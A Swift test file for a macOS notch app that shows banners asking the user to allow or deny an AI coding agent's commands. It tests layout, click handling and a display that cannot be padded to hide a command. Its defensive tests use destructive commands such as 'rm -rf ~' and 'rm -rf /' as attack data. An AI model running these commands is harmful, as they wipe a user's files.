        #expect(size.width >= 380 && size.height >= 104, "\(c.kind): a real size")
        // What the banner would like to be, given nothing: never bigger than its frame.
        let wanted = NSHostingView(rootView: banner(c, more: 12, gate: gate, log: log).inClosedIsland(topInset: notchInset)).fittingSize
        #expect(wanted.width <= size.width + 0.5 && wanted.height <= size.height + 0.5, "\(c.kind): wants \(wanted) of \(size)")
        // Drawn in a big black room: nothing at all outside the frame (the command is clipped in its box, every line cut).
        let screen = Screen(banner(c, more: 12, gate: gate, log: log).inClosedIsland(topInset: notchInset), size: size,
                            room: CGSize(width: 300, height: 400))
        #expect(!screen.hasInk(outside: CGRect(origin: .zero, size: size)), "\(c.kind): something is drawn outside the \(size) frame")
        #expect(screen.hasInk(outside: .zero), "\(c.kind): it drew something")
    }

    // The words: one line of the name with no line break, control or reordering character; the command capped, with how much is left.
    let words = AgentBannerSummary(cards[0], more: 0)
    #expect(!words.name.isEmpty && words.name.count <= SessionLabel.maxCharacters)
    #expect(!words.name.unicodeScalars.contains { CharacterSet.newlines.contains($0) || $0.properties.generalCategory == .control
        || (0x202A...0x202E).contains($0.value) || (0x2066...0x2069).contains($0.value) })
    #expect(words.name.contains("שלום") && words.name.contains("👨‍👩‍👧‍👦"), "right-to-left text and emoji stay")
    let shown = try #require(words.display)
    #expect(shown.wasCut && shown.text.unicodeScalars.count == AgentLimits.commandDisplayLimit && shown.text.hasSuffix("…"))
    #expect(shown.hiddenScalars == command.unicodeScalars.count - (AgentLimits.commandDisplayLimit - 1), "\(shown.hiddenScalars)")
    #expect(!shown.text.unicodeScalars.contains { ($0.properties.generalCategory == .control && $0 != "\n")
        || (0x202A...0x202E).contains($0.value) || (0x2066...0x2069).contains($0.value) }, "no control or reordering character in the command")
    #expect(shown.text.hasPrefix(" [31m  echo   start"), "the escape is a space (kept, as the line's indent): \(shown.text.prefix(30))")
    #expect(words.folder.count <= 60 && !words.folder.contains("\n"))
    #expect(words.tool.map { $0.count <= 24 } == true)
    #expect(AgentBannerSummary(card(.permission, detail: String(repeating: "a", count: 4_000)), more: 0).display?.hiddenScalars == 0, "4,000 fit")

    // A 20,000-character command cannot be allowed: Deny only.
    let short = Screen(ClosedIsland(banner: banner(card(.permission, detail: "ls"), gate: gate, log: log)))
    let long = Screen(ClosedIsland(banner: banner(card(.permission, detail: command), gate: gate, log: log)))
    #expect(long.patches().accentButtons.isEmpty && long.patches().buttons.count == 1, "\(long.patches().buttons.map(\.rect))")
    // A long command that can be allowed (3,999 scalars, shown whole and scrolling) leaves every button exactly where a short one
    // has it: Allow never moves. The box is as big for one line as for 20,000 characters.
    let longButWhole = Screen(ClosedIsland(banner: banner(card(.permission, detail: String(String(repeating: "echo 0123456789; ", count: 300).prefix(3_999))),
                                                          gate: gate, log: log)))
    #expect(short.patches().buttons.map(\.rect) == longButWhole.patches().buttons.map(\.rect))
    #expect(longButWhole.patches().accentButtons.count == 1)
    // (Compared as an array, not a Set: CGRect is Hashable only from macOS 15, and the package runs on 14.2.)
    let boxRects = [short, long, longButWhole].map { $0.patches().commandBoxes.map(\.rect) }
    // Same place and height for every command; the width may differ by a scroller's width (a Mac set to always show scroll bars, as
    // the CI runner is, takes it from the box only when the command is long enough to scroll).
    #expect(!boxRects[0].isEmpty && boxRects.allSatisfy { rects in
        rects.count == boxRects[0].count && zip(rects, boxRects[0]).allSatisfy { a, b in
            a.minX == b.minX && a.minY == b.minY && a.height == b.height && abs(a.width - b.width) <= 16
        }
    }, "one box size for every command: \(boxRects)")
    // Under the box: the scroll cue for the long one that is whole, and also what was cut for the 20,000-character one.
    let box = try pick(long.patches().commandBoxes, 0)
    let infoLine = infoLineRect(under: box)
    let right = CGRect(x: infoLine.midX, y: infoLine.minY, width: infoLine.maxX - infoLine.midX, height: infoLine.height)
    let left = CGRect(x: infoLine.minX, y: infoLine.minY, width: infoLine.width / 2, height: infoLine.height)
    #expect(!long.isFlat(right) && !long.isFlat(left), "the count of what was cut, and the scroll cue")
    #expect(longButWhole.isFlat(right) && !longButWhole.isFlat(left), "only the scroll cue")
    #expect(short.isFlat(infoLine), "nothing to say for one line")

    // The command's box scrolls: a scroll view whose content is taller than the box.
    let scrolls = scrollViews(in: long.view)
    #expect(scrolls.count == 1, "one scroll view (the command's)")
    if let scroll = scrolls.first, let content = scroll.documentView {
        #expect(content.frame.height > scroll.contentView.bounds.height * 3, "the command runs on below the box: \(content.frame.height)")
        #expect(scroll.frame.height <= 4 * 16, "at most four lines tall: \(scroll.frame.height)")
    }
}

/// Every scroll view under `view`.
@MainActor
private func scrollViews(in view: NSView) -> [NSScrollView] {
    view.subviews.flatMap { ($0 as? NSScrollView).map { [$0] } ?? scrollViews(in: $0) }
}

// MARK: The closed island lets clicks through only while an agent banner shows

@Test @MainActor func theClosedIslandLetsClicksReachTheBannerButtonsOnlyWhileAnAgentBannerShows() throws {
    for mode in [IslandMode.collapsed, .expanded] {
        for focus in [false, true] {
            for agent in [false, true] {
                #expect(IslandPanelController.shouldInterceptMouse(mode: mode, isFocusView: focus, hasAgentBanner: agent)
                        == (mode == .collapsed && !focus && !agent), "\(mode) focus \(focus) agent banner \(agent)")
            }
        }
    }

    // Through the panel's own content view, as IslandPanelController builds it, with its click handling as the controller
    // decides it: clicks reach the banner's buttons, and a click on the banner's background does nothing at all (it neither
    // opens the island nor dismisses anything, even with a calendar alert waiting behind the banner).
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let request = card(.permission)
    func panel(agentBanner: Bool, log: TapLog, islandClicks: TapLog) -> Screen {
        let size = NotchGeometry.agentBannerSize(for: request)
        let content = PanelContentView(frame: CGRect(origin: .zero, size: size))
        let host = NSHostingView(rootView: ClosedIsland(banner: banner(request, gate: gate, log: log)).preferredColorScheme(.dark))
        host.sizingOptions = []
        host.frame = content.bounds
        host.autoresizingMask = [.width, .height]
        content.addSubview(host)
        content.interceptsMouse = IslandPanelController.shouldInterceptMouse(mode: .collapsed, isFocusView: false, hasAgentBanner: agentBanner)
        content.onClick = {
            switch IslandPanelController.clickAction(mode: .collapsed, hasAlert: true, hasAgentBanner: agentBanner) {
            case .dismissAlert: islandClicks.taps.append("dismiss alert")
            case .dismissNotice: islandClicks.taps.append("dismiss notice")
            case .open: islandClicks.taps.append("open island")
            case .nothing: break
            }
        }
        return Screen(host: host, root: content)
    }

    let log = TapLog(), islandClicks = TapLog()
    let open = panel(agentBanner: true, log: log, islandClicks: islandClicks)
    let buttons = open.patches().buttons
    #expect(buttons.count == 2)
    clock.later()
    open.click(try pick(buttons, 1))                                // Deny
    #expect(log.taps == ["deny"] && islandClicks.taps.isEmpty, "the button got the click, the island did not")
    let area = contentArea(for: request)
    let buttonRow = try pick(buttons, 0).rect.midY
    for point in [CGPoint(x: area.midX, y: area.maxY + 4), CGPoint(x: 20, y: area.midY), CGPoint(x: area.maxX - 30, y: buttonRow),
                  CGPoint(x: area.midX, y: area.minY + AgentBanner.headerHeight / 2)] {
        clock.later()
        open.click(point)
        #expect(log.taps == ["deny"] && islandClicks.taps.isEmpty, "a click on the background at \(point) did something: \(islandClicks.taps)")
    }

    // Without an agent banner the closed island takes every click itself: the same click lands on the island, never on a button.
    let log2 = TapLog(), islandClicks2 = TapLog()
    let closed = panel(agentBanner: false, log: log2, islandClicks: islandClicks2)
    clock.later()
    closed.click(try pick(buttons, 0))
    #expect(log2.taps.isEmpty && islandClicks2.taps == ["dismiss alert"])
}

@Test func aClickThatReachesTheClosedIslandDoesNothingWhileAnAgentBannerShows() {
    // The hosting view hands a click no button took (one on the banner's background) on to the panel's own view: while an agent's
    // banner shows on the closed island it does nothing, whatever else is waiting.
    #expect(IslandPanelController.clickAction(mode: .collapsed, hasAlert: false, hasAgentBanner: true) == .nothing)
    #expect(IslandPanelController.clickAction(mode: .collapsed, hasAlert: true, hasAgentBanner: true) == .nothing)
    // As before otherwise: the closed island dismisses a calendar alert, or opens; the open island passes it on.
    #expect(IslandPanelController.clickAction(mode: .collapsed, hasAlert: true, hasAgentBanner: false) == .dismissAlert)
    #expect(IslandPanelController.clickAction(mode: .collapsed, hasAlert: false, hasAgentBanner: false) == .open)
    for alert in [false, true] {
        for agent in [false, true] {
            #expect(IslandPanelController.clickAction(mode: .expanded, hasAlert: alert, hasAgentBanner: agent) == .open)
        }
    }
}

@Test func hoveringTheIslandDoesNotOpenItWhileAnAgentBannerShows() {
    // Hovering an agent banner only holds its countdown; the full island must not open over the question. Otherwise as before.
    #expect(IslandPanelController.hoverMayOpen(hasAgentBanner: true) == false)
    #expect(IslandPanelController.hoverMayOpen(hasAgentBanner: false) == true)
}

// MARK: Clicks on the banner

@Test @MainActor func aClickOnTheBannerBackgroundCallsNothing() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    // (A finished turn whose app is known goes to its session on a click: see the next test. With no app known it does nothing.)
    for request in [card(.permission), card(.question, options: ["Red", "Blue"], answerable: true), card(.finished, app: nil)] {
        let log = TapLog()
        let closed = Screen(ClosedIsland(banner: banner(request, more: 2, gate: gate, log: log)))
        let area = contentArea(for: request)
        let box = closed.patches().commandBoxes.first?.rect
        var points = [CGPoint(x: area.midX, y: area.maxY + 4), CGPoint(x: 20, y: area.midY), CGPoint(x: area.minX + 2, y: area.minY + 4),
                      CGPoint(x: area.maxX - 6, y: area.maxY - 6), CGPoint(x: area.midX, y: area.minY + AgentBanner.headerHeight / 2)]
        if let box { points.append(CGPoint(x: box.midX, y: box.midY)) }
        for point in points {
            clock.later()
            closed.click(point)
        }
        #expect(log.taps.isEmpty, "\(request.kind): \(log.taps)")

        // Over the open island too: a click on the card's background does nothing, and does not reach the tab under it.
        let open = Screen(OpenIsland(banner: banner(request, more: 2, gate: gate, log: log), log: log), size: IslandMetrics.expandedSize)
        let cardPatch = try #require(open.patches().filter { $0.isGrey && abs($0.level - 0.13) < 0.02 && $0.rect.width > 300 }.max { $0.rect.height < $1.rect.height }, "the card")
        for point in [CGPoint(x: cardPatch.rect.minX + 5, y: cardPatch.rect.midY), CGPoint(x: cardPatch.rect.midX, y: cardPatch.rect.maxY - 4),
                      CGPoint(x: cardPatch.rect.maxX - 6, y: cardPatch.rect.maxY - 6)] {
            clock.later()
            open.click(point)
        }
        #expect(log.taps.isEmpty, "\(request.kind), open island: \(log.taps)")
        open.click(CGPoint(x: 10, y: IslandMetrics.expandedSize.height - 10))     // the island itself, away from the card
        #expect(log.taps == ["under"], "the harness can tell: a click beside the card reaches what is under it")
    }
}

@Test @MainActor func aClickOnAFinishedBannerGoesToItsSessionOnceAndTheXOnlyPutsItAway() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })                       // left shut: going to the session answers nothing
    let done = card(.finished, label: "billing-api")
    let size = NotchGeometry.agentBannerSize(for: done)
    let area = contentArea(for: done)

    // Anywhere on the banner (its name, the empty island under it, its side): the session, once, even for a quick double click.
    for point in [CGPoint(x: area.minX + 60, y: area.minY + AgentBanner.headerHeight / 2), CGPoint(x: size.width / 2, y: size.height - 12),
                  CGPoint(x: 24, y: area.midY)] {
        let log = TapLog()
        let screen = Screen(ClosedIsland(banner: banner(done, gate: gate, log: log)), size: size)
        screen.click(point)
        #expect(log.taps == ["open"], "a click at \(point): \(log.taps)")
        screen.click(point)
        screen.click(point)
        #expect(log.taps == ["open"], "a double click goes to the session once: \(log.taps)")
    }
    // The X only puts it away.
    let xLog = TapLog()
    let withX = Screen(ClosedIsland(banner: banner(done, gate: gate, log: xLog)), size: size)
    withX.click(closeButton(for: done))
    #expect(xLog.taps == ["dismiss"])
    // Over the open island too.
    let openLog = TapLog()
    let open = Screen(OpenIsland(banner: banner(done, gate: gate, log: openLog), log: openLog), size: IslandMetrics.expandedSize)
    let cardPatch = try #require(open.patches().filter { $0.isGrey && abs($0.level - 0.13) < 0.02 && $0.rect.width > 300 }.max { $0.rect.height < $1.rect.height }, "the card")
    open.click(CGPoint(x: cardPatch.rect.midX, y: cardPatch.rect.maxY - 5))
    #expect(openLog.taps == ["open"])
    // With no app known (tmux, ssh) there is nowhere to go: a click does nothing.
    let noAppLog = TapLog()
    let noApp = Screen(ClosedIsland(banner: banner(card(.finished, app: nil), gate: gate, log: noAppLog)), size: size)
    noApp.click(CGPoint(x: size.width / 2, y: size.height - 12))
    noApp.click(CGPoint(x: area.minX + 60, y: area.minY + AgentBanner.headerHeight / 2))
    #expect(noAppLog.taps.isEmpty)
}

@Test @MainActor func aClickOnTheWiredFinishedBannerBringsItsAppForwardAndPutsTheBannerAway() throws {
    let rig = Rig()
    rig.send(report("UserPromptSubmit", session: "done", fields: ["prompt": "go"]))
    rig.clock.advance(30)
    rig.send(report("Stop", session: "done", fields: ["background_tasks": [Any]()]))
    let shown = try #require(rig.wiredBanner())
    #expect(shown.card.kind == .finished)
    let size = NotchGeometry.agentBannerSize(for: shown.card)
    let screen = Screen(ClosedIsland(banner: shown), size: size)
    screen.click(CGPoint(x: size.width / 2, y: size.height - 12))
    screen.click(CGPoint(x: size.width / 2, y: size.height - 12))  // the second click of a double click
    #expect(rig.apps.raised == [terminal], "its terminal comes forward, once")
    #expect(rig.model.agentBanner == nil && rig.server.replies.isEmpty, "the banner went; nothing was answered")
}

@Test @MainActor func theCloseButtonOnlyDismisses() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    for request in [card(.permission), card(.question, options: ["Red", "Blue"], answerable: true), card(.finished)] {
        let log = TapLog()
        let screen = Screen(ClosedIsland(banner: banner(request, more: 3, gate: gate, log: log)))
        screen.click(closeButton(for: request))                     // straight away: putting the banner away answers nothing
        #expect(log.taps == ["dismiss"], "\(request.kind): \(log.taps)")
        clock.later()
        screen.click(closeButton(for: request))
        #expect(log.taps == ["dismiss", "dismiss"], "\(request.kind)")
    }
}

@Test @MainActor func eachButtonCallsOnlyItsOwnClosureOnceAndAQuickSecondClickIsIgnored() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    let screen = Screen(ClosedIsland(banner: banner(card(.permission), gate: gate, log: log)))
    let buttons = screen.patches().buttons                          // Allow, Deny
    #expect(buttons.count == 2, "\(buttons.map(\.rect))")
    let (allow, deny) = (try pick(buttons, 0), try pick(buttons, 1))
    screen.click(allow)
    #expect(log.taps.isEmpty, "a click the moment the banner appeared answers nothing")
    clock.later()
    screen.click(allow)
    screen.click(allow)
    screen.click(deny)
    #expect(log.taps == ["allow"], "Allow once; the quick second click and Deny right after are ignored")
    clock.later()
    screen.click(deny)
    screen.click(deny)
    #expect(log.taps == ["allow", "deny"])

    let qlog = TapLog()
    let question = Screen(ClosedIsland(banner: banner(card(.question, options: ["Red", "Green", "Blue"], answerable: true), gate: gate, log: qlog)))
    let options = question.patches().buttons
    clock.later()
    question.click(try pick(options, 2))
    question.click(try pick(options, 2))
    question.click(try pick(options, 0))
    #expect(qlog.taps == ["answer:Blue"], "one answer for a quick double click, whatever the second button")
    clock.later()
    question.click(try pick(options, 0))
    #expect(qlog.taps == ["answer:Blue", "answer:Red"])
}

/// What the island shows now, for a banner drawn from it.
@MainActor @Observable
private final class Shown {
    var card: AgentCard
    var more = 0
    init(_ card: AgentCard) { self.card = card }
}

private struct LiveBanner: View {
    let shown: Shown
    let gate: AnswerGate
    let log: TapLog

    var body: some View { ClosedIsland(banner: banner(shown.card, more: shown.more, gate: gate, log: log)) }
}

@Test @MainActor func aBannerWhoseCardChangesShutsTheGate() throws {
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    let first = card(.permission, id: "A", label: "one")
    let shown = Shown(first)
    let screen = Screen(LiveBanner(shown: shown, gate: gate, log: log))
    #expect(!gate.isOpen, "appearing shuts it")
    let allow = try pick(screen.patches().accentButtons, 0)

    func change(_ what: String, sourceLocation: SourceLocation = #_sourceLocation, _ edit: () -> Void) {
        clock.later()
        #expect(gate.isOpen, sourceLocation: sourceLocation)
        edit()
        screen.settle()
        #expect(!gate.isOpen, "\(what) shuts it", sourceLocation: sourceLocation)
    }
    change("another card in the banner") { shown.card = card(.permission, id: "B", label: "two") }
    screen.click(allow)                                             // a click aimed at A, landing on B the moment it took the banner
    #expect(log.taps.isEmpty, "nothing is answered for a card the person has not seen")
    change("a different count of waiting requests") { shown.more = 3 }
    change("the same id as another kind") { shown.card = card(.question, id: "B", options: ["Red", "Blue"], answerable: true) }
    change("back to a permission") { shown.card = card(.permission, id: "C") }
    clock.later()
    shown.card = shown.card                                         // set to what it already is: nothing moved
    screen.settle()
    #expect(gate.isOpen, "an unchanged banner does not shut it")
    screen.click(try pick(screen.patches().accentButtons, 0))       // Allow where it is drawn now (text metrics differ between macOS versions)
    #expect(log.taps == ["allow"], "a deliberate click later answers the card that is drawn")
}

@Test @MainActor func theBannersOptionButtonsAreShorterThanTheTabsAndFourLongOptionsFitTheirFrame() throws {
    #expect(AgentBanner.optionTitleLimit < AgentCardActions.optionTitleLimit)
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let long = "Use the existing configuration file in the repository"
    let log = TapLog()

    // The tab's buttons keep their 30 characters; the banner's are cut sooner, and never wider than a third of its row.
    func optionWidth(asTheBannerDoes: Bool) -> CGFloat {
        let c = card(.question, options: [long, "No"], answerable: true)
        var actions = AgentCardActions(card: c, gate: gate, onAllow: {}, onDeny: {}, onAnswer: { _ in })
        if asTheBannerDoes {
            actions.optionLimit = AgentBanner.optionTitleLimit
            actions.optionMaxWidth = AgentBanner.optionMaxWidth
        }
        let buttons = Screen(actions.frame(width: 556, alignment: .leading), size: CGSize(width: 556, height: 60)).patches().buttons
        return buttons.first?.rect.width ?? 0                       // the long option comes first
    }
    let tab = optionWidth(asTheBannerDoes: false), inBanner = optionWidth(asTheBannerDoes: true)
    #expect(tab > inBanner + 40, "the tab's \(tab) vs the banner's \(inBanner)")
    #expect(inBanner <= AgentBanner.optionMaxWidth + 0.5 && inBanner > 60, "\(inBanner)")
    // The character limit holds too, where the width would not cut (22 narrow letters fit 110 points, but not 18 characters).
    func narrowWidth(limit: Int) -> CGFloat {
        let c = card(.question, options: [String(repeating: "l", count: 22), "No"], answerable: true)
        var actions = AgentCardActions(card: c, gate: gate, onAllow: {}, onDeny: {}, onAnswer: { _ in })
        actions.optionLimit = limit
        actions.optionMaxWidth = AgentBanner.optionMaxWidth
        return Screen(actions.frame(width: 556, alignment: .leading), size: CGSize(width: 556, height: 60)).patches().buttons.first?.rect.width ?? 0
    }
    #expect(narrowWidth(limit: AgentBanner.optionTitleLimit) < narrowWidth(limit: AgentCardActions.optionTitleLimit) - 2,
            "\(narrowWidth(limit: AgentBanner.optionTitleLimit)) vs \(narrowWidth(limit: AgentCardActions.optionTitleLimit))")

    // Two options fit one row of the 140-point question banner; four long ones fit the 170-point one.
    for options in [[long, long + " two"], [long, long + " two", long + " three", long + " four"], ["Red", "Green", "Blue"]] {
        let c = card(.question, detail: "Which one should I use for this project, and why?", options: options, answerable: true)
        let screen = Screen(ClosedIsland(banner: banner(c, gate: gate, log: log)))
        let buttons = screen.patches().buttons
        let area = contentArea(for: c)
        #expect(buttons.count == options.count, "\(options.count) options: \(buttons.map(\.rect))")
        #expect(buttons.allSatisfy { area.contains($0.rect) }, "\(options.count) options: every button inside \(area): \(buttons.map(\.rect))")
    }
}

@Test @MainActor func aQuestionWithMoreOptionsThanTheBannerShowsIsLeftToTheTabAndTheTerminal() throws {
    // Claude Code asks with two to four options. A question with more is never offered as a few of its options on the banner
    // (the person would pick without seeing the others): the banner points to the terminal, and the tab lists them all.
    let clock = Clock()
    let gate = AnswerGate(now: { clock.now })
    let log = TapLog()
    let names = ["Alpha", "Bravo", "Charlie", "Delta", "Echo"]          // wide enough to be counted as buttons
    let five = card(.question, detail: "Pick one", options: names, answerable: true)
    let screen = Screen(ClosedIsland(banner: banner(five, gate: gate, log: log)))
    let buttons = screen.patches().buttons
    #expect(buttons.isEmpty, "no option button, only the note that says to answer in the terminal: \(buttons.map(\.rect))")
    let four = Screen(ClosedIsland(banner: banner(card(.question, detail: "Pick one", options: Array(names.prefix(4)), answerable: true), gate: gate, log: log)))
    #expect(four.patches().buttons.count == 4, "four options")
    // The note stands where the four-option banner has its first button, and a click there answers nothing.
    let firstOfFour = try pick(four.patches().buttons, 0)
    #expect(!screen.isFlat(firstOfFour.rect), "the note is drawn in the buttons' row")
    clock.later()
    screen.click(firstOfFour)
    #expect(log.taps.isEmpty)
    #expect(AgentCardOffer(five).options.count == 5, "the tab still offers every one of them")
}

// MARK: Wired to the controller

@Test @MainActor func theWiredBannerAnswersItsOwnCardThroughTheController() throws {
    let rig = Rig()
    let a = rig.send(permission(session: "a", command: "npm test"))
    let b = rig.send(permission(session: "b"))
    let shown = try #require(rig.wiredBanner())
    #expect(shown.card.connection == a && shown.more == 1)
    let screen = Screen(ClosedIsland(banner: shown))
    let buttons = screen.patches().buttons                          // Allow, Deny
    #expect(buttons.count == 2)

    screen.click(closeButton(for: shown.card))                      // the X: nothing is answered, nothing comes forward
    #expect(rig.apps.raised.isEmpty && rig.server.replies.isEmpty)
    #expect(rig.model.agentBanner?.connection == b, "its banner went (the request waits in the tab); the next one is up")
    #expect(rig.card(a) != nil)

    let next = Screen(ClosedIsland(banner: try #require(rig.wiredBanner())))
    let nextButtons = next.patches().buttons
    next.click(try pick(nextButtons, 0))
    #expect(rig.server.replies.isEmpty, "the gate: the banner has just appeared")
    rig.clock.later()
    next.click(try pick(nextButtons, 0))
    next.click(try pick(nextButtons, 0))
    #expect(rig.sent == [b] && rig.server.replies.first?.reply.decision == "allow", "one allow, to b's own connection")
    #expect(rig.card(a) != nil && rig.model.agentPendingCount == 1)
}

@Test @MainActor func theCloseButtonOfTheWiredBannerPutsItAwayAndTheRequestStaysPending() throws {
    let rig = Rig()
    let a = rig.send(permission(session: "a"))
    let shown = try #require(rig.wiredBanner())
    let screen = Screen(ClosedIsland(banner: shown))
    screen.click(closeButton(for: shown.card))
    #expect(rig.model.agentBanner == nil && rig.card(a) != nil && rig.server.replies.isEmpty)
    #expect(rig.model.agentPendingCount == 1, "it waits in the tab, counted in the badge")
}

@Test @MainActor func aCloseClickAimedAtABannerThatHasGoneDoesNotPutAwayTheNextOne() throws {
    let rig = Rig()
    let a = rig.send(permission(session: "a"))
    let b = rig.send(permission(session: "b"))
    let drawnForA = try #require(rig.wiredBanner())
    rig.close(a)                                                    // answered in the terminal: b takes the banner at once
    #expect(rig.model.agentBanner?.connection == b)
    drawnForA.onDismiss()                                           // the X of a's banner, clicked a moment too late
    #expect(rig.model.agentBanner?.connection == b, "b's banner stays: the click was aimed at a's")
    drawnForA.onAllow()                                             // and a's Allow, late: a is gone, nothing is sent
    #expect(rig.server.replies.isEmpty && rig.card(b) != nil)
    // While it is the banner on the island, the same X puts it away (so the check above is not just an X that does nothing).
    try #require(rig.wiredBanner()).onDismiss()
    #expect(rig.model.agentBanner == nil && rig.card(b) != nil)
}

// MARK: One banner at a time, put up by the controller alone

@Test @MainActor func aSecondAgentBannerDoesNotReplaceTheFirst() throws {
    let rig = Rig()
    let a = rig.send(permission(session: "a", command: "npm test"))
    let first = try #require(rig.model.agentBanner)
    #expect(first.connection == a && rig.model.agentMoreCount == 0)
    let screen = Screen(ClosedIsland(banner: try #require(rig.wiredBanner())))
    let allow = try pick(screen.patches().accentButtons, 0)

    let b = rig.send(permission(session: "b", command: "rm -rf build"))
    #expect(rig.model.agentBanner == first, "the first request keeps the banner")
    #expect(rig.model.agentMoreCount == 1)
    rig.send(question(session: "c", text: "Which colour?", options: ["Red", "Blue"]))
    #expect(rig.model.agentBanner == first && rig.model.agentMoreCount == 2)
    #expect(rig.model.agentPendingCount == 3)

    // On screen it is still the first request's banner, and its Allow answers the first request only.
    let redrawn = Screen(ClosedIsland(banner: try #require(rig.wiredBanner())))
    #expect(changes(screen, redrawn).map { $0.minX > allow.rect.maxX || $0.maxY < allow.rect.minY } ?? true,
            "only the +N more count changed, never the buttons")
    rig.clock.later()
    redrawn.click(allow)
    #expect(rig.sent == [a], "allow went to the first request, not to the newer one")
    #expect(rig.card(b) != nil)
}

@Test @MainActor func theBannerOnTheIslandIsPutUpAndTakenDownOnlyByTheController() throws {
    // Every way the banner can go (its X, an answer, the request ending elsewhere, its 30 seconds) runs through the controller,
    // which then puts up the next request that has not had a banner: a banner that took itself down (or replaced itself) would
    // leave the controller thinking it is still up, and the next request would never show.
    let rig = Rig()
    let ids = (0..<4).map { rig.send(permission(session: "s\($0)")) }
    var seen: [AgentConnectionID?] = [rig.model.agentBanner?.connection]

    func screenNow() throws -> Screen { Screen(ClosedIsland(banner: try #require(rig.wiredBanner()))) }
    var screen = try screenNow()
    screen.click(closeButton(for: try #require(rig.model.agentBanner)))     // 1: the X
    seen.append(rig.model.agentBanner?.connection)
    screen = try screenNow()
    rig.clock.later()
    screen.click(try pick(screen.patches().buttons, 1))                     // 2: Deny
    seen.append(rig.model.agentBanner?.connection)
    rig.close(try #require(rig.model.agentBanner?.connection))              // 3: answered in the terminal
    seen.append(rig.model.agentBanner?.connection)
    let countdown = try #require(rig.timers.active.first { $0.date == rig.clock.now.addingTimeInterval(AgentLimits.bannerSeconds) })
    countdown.action()                                                      // 4: its 30 seconds
    seen.append(rig.model.agentBanner?.connection)

    #expect(seen == [ids[0], ids[1], ids[2], ids[3], nil], "\(seen)")
    #expect(rig.sent == [ids[1]] && rig.server.replies.first?.reply.decision == "deny", "only the one Deny was ever sent")
    #expect(rig.controller.pending.map(\.connection) == [ids[0], ids[3]], "the ones put away wait in the tab")
}

// MARK: Command display (shared by the banner and the tab): the person approves what will actually run

/// The display's lines.
private func lines(_ display: AgentCommandDisplay) -> [String] { display.text.components(separatedBy: "\n") }

@Test func blankLinesCollapseIntoOneMarkerSoPaddingCanNeverPushTheCommandOutOfView() {
    let attack = "ls" + String(repeating: "\n", count: 81) + "rm -rf ~"     // ls, 80 blank lines, rm -rf ~
    let shown = AgentCommandDisplay(attack)
    #expect(lines(shown) == ["ls", "⋮ 80 blank lines ⋮", "rm -rf ~"], "\(lines(shown).prefix(5))")
    #expect(lines(shown).prefix(4).contains("rm -rf ~") && !shown.wasCut)
    // Lines of only spaces, tabs, carriage returns, ideographic spaces or control characters (shown as spaces) are blank too.
    let padded = "echo a\n   \n\t\t\n\u{1B}\u{7F}\u{9B}\n \r\n\u{3000}\nrm -rf ~"
    #expect(lines(AgentCommandDisplay(padded)) == ["echo a", "⋮ 5 blank lines ⋮", "rm -rf ~"])
    // A line with an invisible mark on it is not blank: it is a line of the command, drawn and counted.
    #expect(lines(AgentCommandDisplay("echo a\n   \n\t\t\n\u{200B}\n \r\n\u{3000}\nrm -rf ~")) == ["echo a", "", "", "\u{200B}", "", "", "rm -rf ~"])
    // One or two blank lines are kept (as empty lines); the count is always the real one.
    #expect(lines(AgentCommandDisplay("a\n\nb\n  \n\nc")) == ["a", "", "b", "", "", "c"])
    #expect(lines(AgentCommandDisplay("a\n\n\n\nb")) == ["a", "⋮ 3 blank lines ⋮", "b"])
    #expect(lines(AgentCommandDisplay(String(repeating: "\n", count: 50) + "rm -rf /")) == ["⋮ 50 blank lines ⋮", "rm -rf /"], "in front too")
    #expect(lines(AgentCommandDisplay("make\n" + String(repeating: "\n", count: 40))) == ["make"], "blank lines at the end hide nothing")
    // A million blank lines take one line to show, and hide nothing.
    let huge = AgentCommandDisplay("ls" + String(repeating: "\n", count: 1_000_001) + "rm -rf ~")
    #expect(lines(huge) == ["ls", "⋮ 1000000 blank lines ⋮", "rm -rf ~"] && !huge.wasCut)
}

@Test func linesOfOnlyInvisibleMarksAreLinesOfTheCommandNeverCollapsed() {
    // Format and invisible characters are not White_Space: a line made of them is content, whatever it looks like.
    for scalar in ["\u{200B}", "\u{FEFF}", "\u{00AD}", "\u{2060}", "\u{E0041}", "\u{061C}", "\u{0600}", "\u{180E}", "\u{200E}", "\u{202E}"] {
        let shown = AgentCommandDisplay("ls\n" + String(repeating: scalar + "\n", count: 3) + "rm -rf ~")
        #expect(lines(shown).count == 5 && !shown.text.contains("blank lines"), "U+\(String(scalar.unicodeScalars.first!.value, radix: 16, uppercase: true)): \(lines(shown))")
        #expect(lines(shown).last == "rm -rf ~")
    }
    // Control characters are shown as spaces, so lines of only them stay blank.
    #expect(lines(AgentCommandDisplay("ls\n" + String(repeating: "\u{1B}\u{7F}\u{9B}\u{0}\n", count: 3) + "rm")) == ["ls", "⋮ 3 blank lines ⋮", "rm"])
    // Eighty lines of zero-width spaces are eighty lines.
    let zwsp = AgentCommandDisplay("ls\n" + String(repeating: "\u{200B}\n", count: 80) + "rm -rf ~")
    #expect(lines(zwsp).count == 82 && !lines(zwsp).prefix(4).contains("rm -rf ~") && lines(zwsp).last == "rm -rf ~")
}

@Test @MainActor func eightyLinesOfZeroWidthSpacesPutTheCommandBelowTheBoxAndTheCueSaysSo() throws {
    let log = LayoutLog()
    let screen = commandBoxScreen("ls\n" + String(repeating: "\u{200B}\n", count: 80) + "rm -rf ~", asBanner: true, log: log)
    settle(screen, until: { log.last?.drawnHeight != nil })
    let layout = try #require(log.last)
    let scroll = try #require(allScrollViews(in: screen.view).first)
    let drawn = try #require(scroll.documentView).frame.height
    let hidden = Int(((drawn - scroll.contentView.bounds.height) / layout.lineHeight - 0.02).rounded(.up))
    #expect(hidden >= 77, "the 82 lines are drawn: \(hidden) below the box")
    #expect(abs(layout.overflow - hidden) <= 1 && layout.overflow >= 77, "the cue says \(layout.overflow)")
}

@Test @MainActor func theCommandAfterEightyBlankLinesIsInTheBannersFirstLines() throws {
    let gate = AnswerGate()
    let log = TapLog()
    func shot(_ last: String) -> Screen {
        Screen(ClosedIsland(banner: banner(card(.permission, detail: "ls" + String(repeating: "\n", count: 81) + last), gate: gate, log: log)))
    }
    let screen = shot("rm -rf ~")
